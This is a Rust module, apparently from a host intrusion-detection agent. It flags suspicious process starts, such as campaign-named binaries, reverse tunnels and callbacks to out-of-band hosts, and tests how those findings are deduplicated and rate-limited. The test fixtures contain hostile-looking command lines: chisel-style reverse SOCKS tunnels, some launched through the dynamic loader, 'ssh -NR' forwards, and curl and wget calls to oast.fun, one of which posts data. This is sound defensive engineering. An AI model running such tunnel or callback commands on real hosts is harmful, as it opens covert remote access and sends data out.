//! Rules that go by nothing but how a program was started. They are the same
//! on every system, and look at a start once.

use super::{campaign, sends, starts, tunnels, Memory};
use crate::config::Config;
use crate::detect::procs::{self, Captured};
use crate::detect::rule_active;
use crate::util::clip;
use std::time::Duration;
use tripvex_common::{Finding, ProcInfo, Severity};

const RULES: [&str; 3] = [campaign::RULE, sends::DROP_RULE, tunnels::RULE];
/// Until a host has been up for so long, more of what always runs there comes
/// up (containers, for one).
const COMES_UP: Duration = Duration::from_secs(600);

/// What one of these rules says about a start.
pub struct Told {
    pub finding: Finding,
    /// The same thing again, whichever process it is.
    pub key: String,
    /// Passwords in the command line, which are not to be shown.
    pub hide: Vec<String>,
}

impl Told {
    /// How this is noted. `sure`: as something bad.
    fn what(&self, sure: bool) -> String {
        let sure = if sure { "|sure" } else { "" };
        format!("{}|{}{}", self.finding.rule, self.key, sure)
    }
}

/// What is asked of the host.
pub struct Here<'a> {
    pub cfg: &'a Config,
    /// Days since 1970.
    pub today: u64,
    /// All that belongs to this host has started by now.
    pub is_up: bool,
    /// Can only root have put this file there?
    pub by_root: &'a dyn Fn(&str) -> bool,
    /// The arguments of a process, one by one, if they can still be had so.
    pub argv: &'a dyn Fn(&ProcInfo) -> Option<Vec<String>>,
}

/// Judge what has started, on this host and today. `all`: what runs.
pub fn judge<'a>(
    cfg: &Config,
    started: impl Iterator<Item = &'a Captured>,
    all: &[ProcInfo],
    memory: &mut Memory,
) -> Vec<Finding> {
    let places = std::cell::LazyCell::new(super::places::Places::now);
    let here = Here {
        cfg,
        today: super::today(),
        is_up: crate::util::up_for() >= COMES_UP,
        by_root: &|f| campaign::by_root(&places, f),
        argv: &procs::real_arguments,
    };
    here.judge(started, all, memory)
}

impl Here<'_> {
    fn judge<'a>(
        &self,
        started: impl Iterator<Item = &'a Captured>,
        all: &[ProcInfo],
        memory: &mut Memory,
    ) -> Vec<Finding> {
        let on = RULES.map(|r| rule_active(self.cfg, r));
        if !on.contains(&true) {
            return Vec::new();
        }
        let mut out = Vec::new();
        for c in started {
            let real = starts::behind_loader(&c.p);
            let p = real.as_ref().unwrap_or(&c.p);
            for t in self.found(on, &c.p, p) {
                out.extend(self.tell(p, &c.ancestors, t, memory));
            }
        }
        // (What runs for months has started once, and is no news when it does
        // so again.)
        if memory.seen_running != self.today {
            for started in all {
                let real = starts::behind_loader(started);
                let p = real.as_ref().unwrap_or(started);
                for t in self.found(on, started, p) {
                    for key in [t.what(false), t.what(true)] {
                        let told = &mut memory.by_arguments;
                        told.tell_if(&p.user, &key, self.today, || false);
                    }
                }
            }
            memory.seen_running = self.today;
            memory.changed = true;
        }
        // (Each rule by itself: one can be switched on later than another.)
        for (rule, _) in RULES.iter().zip(on).filter(|(_, on)| *on && self.is_up) {
            memory.changed |= memory.looked.insert(rule.to_string());
        }
        out
    }

    /// What the rules that are `on` say of one program. `p`: what runs, where
    /// the dynamic loader was asked to start it.
    fn found(&self, on: [bool; 3], started: &ProcInfo, p: &ProcInfo) -> Vec<Told> {
        if procs::allowed(p, self.cfg) || procs::allowed(started, self.cfg) {
            return Vec::new();
        }
        let found = [
            on[0].then(|| campaign::process(p, self.by_root)).flatten(),
            on[1].then(|| sends::dropped(p)).flatten(),
            on[2].then(|| self.tunnel(started, p)).flatten(),
        ];
        found.into_iter().flatten().collect()
    }

    fn tunnel(&self, started: &ProcInfo, p: &ProcInfo) -> Option<Told> {
        // (That rule has it already.)
        let told = rule_active(self.cfg, "proc.attack_tool");
        if told && procs::attack_tool(started, self.cfg).is_some() {
            return None;
        }
        let mut argv = (self.argv)(started);
        if started.exe != p.exe {
            argv = argv.and_then(|a| Some(a[starts::loaded(&a)?..].to_vec()));
        }
        tunnels::opened(p, argv.as_deref())
    }

    /// Is this to be told, and how? The same thing once, and at most so many
    /// a day about one user. What was there before the rule was is never high:
    /// it may have been there for years.
    fn tell(
        &self,
        p: &ProcInfo,
        above: &[ProcInfo],
        t: Told,
        memory: &mut Memory,
    ) -> Option<Finding> {
        let sure = t.finding.severity >= Severity::High;
        // (What gets worse is told again.)
        let (what, unsure) = (t.what(sure), t.what(false));
        let mut f = t.finding;
        let learn = !memory.looked.contains(&f.rule);
        if learn && sure {
            f.severity = Severity::Medium;
            f.detail.push_str(
                " It was already running, or came up with the host, when this rule first looked.",
            );
        }
        // (Many have a tunnel that was always there.)
        let quiet = learn && !sure && f.rule == tunnels::RULE;
        let daily = &mut memory.daily;
        let room = || quiet || daily.room(&f.rule, f.severity, &p.user, self.today);
        let told = &mut memory.by_arguments;
        let new = told.tell_if(&p.user, &what, self.today, room);
        if sure {
            // (Another time it may be gone before it can be checked.)
            told.tell_if(&p.user, &unsure, self.today, || new);
        }
        (new && !quiet).then(|| {
            let by = above.first();
            let by = by.map(|a| clip(&tunnels::masked(&a.cmdline, &t.hide), 300));
            f.key(format!("{}|{}", p.user, what))
                .ev("started_by", by.unwrap_or_default())
        })
    }
}

#[cfg(test)]
mod tests {
    use super::super::starts::tests::p;
    use super::super::told::AGAIN_DAYS;
    use super::super::{Extended, RULES};
    use super::*;
    use crate::state::State;
    use tripvex_common::Severity::*;

    const DAY: u64 = 20_800;
    /// Seen for forty days, then gone for long enough.
    const BACK: u64 = DAY + 39 + AGAIN_DAYS + 1;

    fn extended() -> Config {
        Config::parse("[detect]\nprofile = \"extended\"").unwrap()
    }

    fn start(exe: &str, cmd: &str, user: &str) -> Captured {
        let shell = p(8, 1, "/usr/bin/bash", "bash -c PASSWORD=abc ./x");
        Captured {
            started_by: Vec::new(),
            opened: false,
            p: ProcInfo {
                user: user.into(),
                ..p(9, 8, exe, cmd)
            },
            ancestors: vec![shell],
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        }
    }

    fn here(cfg: &Config, today: u64) -> Here<'_> {
        Here {
            cfg,
            today,
            is_up: true,
            by_root: &|f| f.starts_with("/usr/local/"),
            argv: &|p| Some(p.cmdline.split(' ').map(String::from).collect()),
        }
    }

    fn judged(cfg: &Config, today: u64, started: &[Captured], m: &mut Memory) -> Vec<Finding> {
        here(cfg, today).judge(started.iter(), &[], m)
    }

    /// Of something that is on all the time, and of a job.
    #[test]
    fn once_and_again_when_it_was_gone_for_a_month() {
        let cfg = extended();
        let bad = [start("/usr/local/bin/artx-1", "artx-1", "root")];
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let found = |day: u64, m: &mut Memory| {
            let f = judged(&cfg, day, &bad, m);
            f.into_iter().map(|f| f.severity).collect::<Vec<_>>()
        };
        assert_eq!(found(DAY, &mut m), [High]);
        assert_eq!(
            (1..40).map(|d| found(DAY + d, &mut m).len()).sum::<usize>(),
            0
        );
        assert_eq!(found(BACK, &mut m), [High]);
        // Another number in the name is nothing new, another user is.
        let other = [start("/usr/local/bin/artx-2", "artx-2", "root")];
        assert!(judged(&cfg, BACK + 1, &other, &mut m).is_empty());
        let other = [start("/usr/local/bin/artx-2", "artx-2", "ann")];
        assert_eq!(judged(&cfg, BACK + 1, &other, &mut m).len(), 1);
    }

    /// A state file of 0.8.0 knows none of this.
    #[test]
    fn what_was_always_there_is_never_high() {
        let cfg = extended();
        let bad = [start("/usr/local/bin/artx-1", "artx-1", "root")];
        let mut m: Memory = serde_json::from_str("{\"learned\":true}").unwrap();
        let f = judged(&cfg, DAY, &bad, &mut m);
        assert_eq!((f.len(), f[0].severity), (1, Medium));
        assert!(f[0].detail.contains("already running"));
        assert_eq!(f[0].evidence["started_by"], "bash -c PASSWORD=abc ./x");
        assert!(m.take_changed());
        // (Nor when it is started again.)
        let mut m: Memory = serde_json::from_str(&serde_json::to_string(&m).unwrap()).unwrap();
        assert!(judged(&cfg, DAY + 1, &bad, &mut m).is_empty());
        m.start_over();
        assert_eq!(judged(&cfg, DAY + 1, &bad, &mut m)[0].severity, Medium);
    }

    /// Switched off over the summer: nothing was gone, nobody looked. Nor does
    /// a clock that is ahead for an hour change anything.
    #[test]
    fn a_host_that_was_off_for_a_month_knows_its_own_tunnel() {
        let cfg = extended();
        let mut m: Memory = serde_json::from_str("{\"learned\":true}").unwrap();
        let own = || start("/opt/x", "x client 192.0.2.7:80 R:socks", "root");
        let mut look = |today: u64, started: &[Captured]| {
            m.runs_today(today);
            judged(&cfg, today, started, &mut m).len()
        };
        // The first look after the update, and each day after that.
        assert_eq!(look(DAY, &[own()]), 1);
        assert_eq!((1..10).map(|d| look(DAY + d, &[own()])).sum::<usize>(), 0);
        for day in [DAY + 100, DAY + 900, DAY + 101] {
            assert_eq!(look(day, &[own()]), 0, "{}", day);
        }
        // It was gone for so long while the agent ran.
        assert_eq!((102..140).map(|d| look(DAY + d, &[])).sum::<usize>(), 0);
        assert_eq!(look(DAY + 140, &[own()]), 1);
    }

    #[test]
    fn nobody_buries_the_rest_under_many() {
        let cfg = extended();
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let name = |i: u32| {
            let letters = |n: u32| char::from(b'a' + (n % 26) as u8);
            format!("/tmp/artx-{}{}", letters(i / 26), letters(i))
        };
        let many: Vec<Captured> = (0..500).map(|i| start(&name(i), "x", "ann")).collect();
        assert_eq!(judged(&cfg, DAY, &many, &mut m).len(), 10);
        assert_eq!(m.daily.summaries().len(), 1);
        // What somebody else does is told all the same, and the rest tomorrow.
        let other = [start("/tmp/artx-x", "x", "root")];
        assert_eq!(judged(&cfg, DAY, &other, &mut m).len(), 1);
        assert_eq!(judged(&cfg, DAY + 1, &many[20..], &mut m).len(), 10);
    }

    /// All containers share what is remembered of them. One that is taken over
    /// must not make the agent tell of another one's again.
    #[test]
    fn nobody_makes_it_forget_what_others_have() {
        let cfg = extended();
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let tunnel =
            |to: &str, user: &str| start("/opt/x", &format!("x client {to}:80 R:socks"), user);
        let own = [tunnel("192.0.2.7", "container-uid:0")];
        assert_eq!(judged(&cfg, DAY, &own, &mut m)[0].severity, High);
        let to = |i: u32| tunnel(&format!("h{i}.example.com"), "container-uid:1");
        let many: Vec<Captured> = (0..500).map(to).collect();
        assert_eq!(judged(&cfg, DAY, &many, &mut m).len(), 9);
        assert!(judged(&cfg, DAY + 1, &own, &mut m).is_empty());
    }

    fn severities(cfg: &Config, day: u64, c: Captured, m: &mut Memory) -> Vec<Severity> {
        let f = judged(cfg, day, &[c], m);
        f.into_iter().map(|f| f.severity).collect()
    }

    /// A support tunnel that is opened every day, or by a unit at each start.
    #[test]
    fn the_same_tunnel_on_forty_days_is_one_finding() {
        let cfg = extended();
        for (cmd, want) in [
            ("x client 192.0.2.7:80 R:socks", High),
            ("x -NR 80:localhost:80 u@h.example.com", Medium),
        ] {
            let mut m = Memory::default();
            judged(&cfg, DAY, &[], &mut m);
            let mut on = |day| severities(&cfg, day, start("/opt/x", cmd, "root"), &mut m);
            assert_eq!(on(DAY), [want]);
            assert!((1..40).all(|d| on(DAY + d).is_empty()));
            assert_eq!(on(BACK), [want]);
        }
    }

    /// It was started once, and is there all the time: that is no reason to
    /// tell of it again when the host was restarted.
    #[test]
    fn one_that_has_run_for_months_is_still_known() {
        let cfg = extended();
        for (cmd, want) in [
            ("x client 192.0.2.7:80 R:socks", High),
            ("x -NR 80:localhost:80 u@h.example.com", Medium),
        ] {
            let mut m = Memory::default();
            judged(&cfg, DAY, &[], &mut m);
            let new = [start("/opt/x", cmd, "root")];
            let all = [new[0].p.clone()];
            let on = |day, started: &[Captured], m: &mut Memory| {
                here(&cfg, day).judge(started.iter(), &all, m).len()
            };
            assert_eq!(on(DAY, &new, &mut m), 1, "{:?}", want);
            assert!((1..45).all(|d| on(DAY + d, &[], &mut m) == 0));
            assert!(m.take_changed());
            assert_eq!(on(DAY + 45, &new, &mut m), 0);
        }
    }

    /// The agent was updated and the host restarted: what comes up after the
    /// agent was there before the rule was, too.
    #[test]
    fn what_starts_with_the_host_was_there_before() {
        let cfg = extended();
        let late = [start("/opt/x", "x client 192.0.2.7:80 R:socks", "root")];
        let ssh = [start("/opt/y", "y -NR 80:a:80 u@h.example.com", "root")];
        let booting = |started: &[Captured], m: &mut Memory| {
            let here = Here {
                is_up: false,
                ..here(&cfg, DAY)
            };
            here.judge(started.iter(), &[], m)
        };
        let mut m: Memory = serde_json::from_str("{\"learned\":true}").unwrap();
        booting(&[], &mut m);
        assert_eq!(booting(&late, &mut m)[0].severity, Medium);
        assert!(booting(&ssh, &mut m).is_empty());
        judged(&cfg, DAY, &[], &mut m);
        assert!(judged(&cfg, DAY, &late, &mut m).is_empty());
        assert!(judged(&cfg, DAY, &ssh, &mut m).is_empty());
        // Once that is over, it is over.
        let new = [start("/opt/x", "x client 192.0.2.8:80 R:socks", "root")];
        assert_eq!(booting(&new, &mut m)[0].severity, High);
    }

    /// It has ended before its arguments could be read.
    #[test]
    fn what_could_not_be_checked() {
        let cfg = extended();
        let c = [start("/opt/x", "x client 192.0.2.7:80 R:socks", "root")];
        let late = Here {
            argv: &|_| None,
            ..here(&cfg, DAY)
        };
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let f = late.judge(c.iter(), &[], &mut m);
        assert_eq!((f.len(), f[0].severity), (1, Medium));
        assert_eq!(judged(&cfg, DAY, &c, &mut m)[0].severity, High);
        // The other way round it is no news.
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        assert_eq!(judged(&cfg, DAY, &c, &mut m).len(), 1);
        assert!(late.judge(c.iter(), &[], &mut m).is_empty());
    }

    #[test]
    fn tunnels_that_were_always_there() {
        let cfg = extended();
        let mut m: Memory = serde_json::from_str("{\"learned\":true}").unwrap();
        let ssh = |to: &str| start("/usr/bin/ssh", &format!("ssh -NR 80:a:80 {}", to), "ann");
        let chisel = || start("/opt/x", "x client 192.0.2.7:80 R:socks", "root");
        // The first pass learns, and tells only what hardly anybody needs.
        let f = judged(&cfg, DAY, &[ssh("h1"), chisel()], &mut m);
        assert_eq!((f.len(), f[0].severity), (1, Medium));
        assert_eq!(f[0].evidence["tunnel"], "chisel");
        assert!(severities(&cfg, DAY, chisel(), &mut m).is_empty());
        assert!(severities(&cfg, DAY, ssh("h1"), &mut m).is_empty());
        assert_eq!(severities(&cfg, DAY, ssh("h2"), &mut m), [Medium]);
        // Many destinations: ten, and nothing of others is forgotten.
        let many: Vec<Captured> = (0..500).map(|i| ssh(&format!("m{}", i))).collect();
        assert_eq!(judged(&cfg, DAY, &many, &mut m).len(), 9);
        assert!(severities(&cfg, DAY, chisel(), &mut m).is_empty());
        assert_eq!(m.daily.summaries().len(), 1);
    }

    /// `proc.attack_tool` has a chisel that is called chisel.
    #[test]
    fn a_tool_with_its_own_name_is_told_by_one_rule() {
        let cmd = "chisel client 192.0.2.7:80 R:socks";
        let c = || start("/opt/chisel", cmd, "root");
        let cfg = extended();
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        assert!(severities(&cfg, DAY, c(), &mut m).is_empty());
        assert!(procs::attack_tool(&c().p, &cfg).is_some());
        let text =
            "[detect]\nprofile = \"extended\"\n[rules.\"proc.attack_tool\"]\nenabled = false";
        let off = Config::parse(text).unwrap();
        assert_eq!(severities(&off, DAY, c(), &mut m), [High]);
    }

    /// The name of a file can have a space in it.
    #[test]
    fn behind_the_dynamic_loader_under_an_odd_name() {
        let cfg = extended();
        let argv = [
            "ld.so",
            "--argv0",
            "x",
            "/tmp/a b",
            "client",
            "h.example.com:80",
            "R:socks",
        ];
        let odd = Here {
            argv: &|_| Some(argv.map(String::from).to_vec()),
            ..here(&cfg, DAY)
        };
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let c = [start(
            "/lib64/ld-linux-x86-64.so.2",
            &argv.join(" "),
            "root",
        )];
        let f = odd.judge(c.iter(), &[], &mut m);
        assert_eq!((f.len(), f[0].severity), (1, High));
    }

    #[test]
    fn behind_the_dynamic_loader_and_without_passwords() {
        let cfg = extended();
        let mut m = Memory::default();
        judged(&cfg, DAY, &[], &mut m);
        let line = "/lib64/ld-linux-x86-64.so.2 /tmp/x client --auth a:bcde 192.0.2.7:80 R:socks";
        let mut c = start("/lib64/ld-linux-x86-64.so.2", line, "root");
        c.ancestors[0].cmdline = format!("sh -c {}", line);
        let f = judged(&cfg, DAY, &[c], &mut m);
        assert_eq!((f.len(), f[0].severity), (1, High));
        assert!(!f[0].evidence.values().any(|v| v.contains("bcde")));
        assert!(f[0].evidence["started_by"].contains("--auth ***"));
    }

    /// Each address there has a name of its own.
    #[test]
    fn a_site_is_told_once_for_each_user_and_program() {
        let cfg = extended();
        let mut m = Memory::default();
        let mut told = |exe: &str, cmd: &str, user: &str| {
            judged(&cfg, DAY, &[start(exe, cmd, user)], &mut m).len()
        };
        let curl = "/usr/bin/curl";
        assert_eq!(told(curl, "curl https://a1.oast.fun/", "ann"), 1);
        assert_eq!(told(curl, "curl -d x https://b2.oast.fun/", "ann"), 0);
        assert_eq!(told(curl, "curl https://a1.oast.fun/", "bob"), 1);
        assert_eq!(told(curl, "curl https://a1.oast.me/", "ann"), 1);
        assert_eq!(told("/usr/bin/wget", "wget https://a1.oast.fun/", "ann"), 1);
    }

    #[test]
    fn allowed_or_off_is_silent() {
        let bad = [start("/usr/local/bin/artx-1", "artx-1", "root")];
        let all = "[detect]\nprofile = \"extended\"\n";
        for text in [
            "".to_string(),
            format!("{all}[rules.\"proc.campaign_name\"]\nenabled = false"),
            format!("{all}[allow]\nprocess_names = [\"artx-1\"]"),
            format!("{all}[allow]\nprocess_paths = [\"/usr/local/bin/\"]"),
        ] {
            let cfg = Config::parse(&text).unwrap();
            let f = judged(&cfg, DAY, &bad, &mut Memory::default());
            assert!(f.is_empty(), "{}", text);
        }
    }

    /// Windows and macOS: what the list of processes shows, and what a log
    /// told of.
    #[test]
    fn where_the_kernel_reports_no_starts() {
        let cfg = extended();
        let mut e = Extended::new(&cfg);
        let mut state = State::default();
        let all = [p(1, 0, "/sbin/launchd", "launchd")];
        assert!(e.elsewhere(&cfg, &mut state, &[], &all).is_empty());
        let mut now = all.to_vec();
        now.push(p(7, 1, "/tmp/artx-seen", "x"));
        let ended = [start("/tmp/artx-gone", "x --password abc", "")];
        let f = e.elsewhere(&cfg, &mut state, &ended, &now);
        assert_eq!(f.len(), 2);
        assert!(f.iter().all(|f| f.severity == Medium));
        assert_eq!(f[0].evidence["cmdline"], "x --password ***");
        assert_eq!(f[0].evidence["started_by"], "bash -c PASSWORD=*** ./x");
        assert!(!state.extended.take_changed(), "it is to be saved");
        assert!(e.elsewhere(&cfg, &mut state, &ended, &now).is_empty());
        let off = Config::default();
        let f = e.elsewhere(&off, &mut State::default(), &ended, &now);
        assert!(f.is_empty());
        assert!(RULES.contains(&campaign::RULE));
    }
}
